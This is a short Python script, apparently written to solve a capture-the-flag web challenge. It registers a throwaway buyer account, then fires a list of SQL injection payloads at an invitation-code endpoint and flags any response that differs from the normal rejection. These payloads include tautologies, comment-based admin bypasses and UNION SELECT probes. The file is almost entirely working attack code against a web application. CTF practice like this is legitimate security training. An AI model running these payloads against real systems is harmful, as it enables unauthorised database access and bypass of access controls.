import requests
import random
import string

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

buyer_user = f"b_{''.join(random.choices(string.ascii_lowercase, k=6))}"
buyer_pass = "pass123"

s = requests.Session()
s.post(f"{BASE_URL}/register/buyer", json={"username": buyer_user, "password": buyer_pass})
s.post(f"{BASE_URL}/login/buyer", json={"username": buyer_user, "password": buyer_pass})

sqli_payloads = [
    "' OR 1=1 --",
    "' OR 1=1 -- -",
    "' OR 1=1 #",
    "' OR '1'='1' --",
    "' OR '1'='1' #",
    "' OR 'a'='a",
    "admin' --",
    "admin' #",
    "') OR ('1'='1",
    "') OR ('1'='1' --",
    "')) OR (('1'='1",
    "' UNION SELECT 1 --",
    "' UNION SELECT 1, 2 --",
    "' UNION SELECT 1, 2, 3 --",
    "' UNION SELECT 'a' --",
    "' UNION SELECT '1' --",
    "1' OR '1'='1",
    "1' OR 1=1 --",
    "true",
    "1",
    "0"
]

print("=== TESTING SQL INJECTION ON /buyer/invite ===")
for p in sqli_payloads:
    r = s.post(f"{BASE_URL}/buyer/invite", json={"invitation": p})
    if r.status_code != 400 or "Invalid invitation code" not in r.text:
        print(f"[+] INTERESTING RESULT for {repr(p)} -> Status: {r.status_code}, Response: {r.text}")
    else:
        print(f"[{r.status_code}] {repr(p):<30} -> {r.text}")
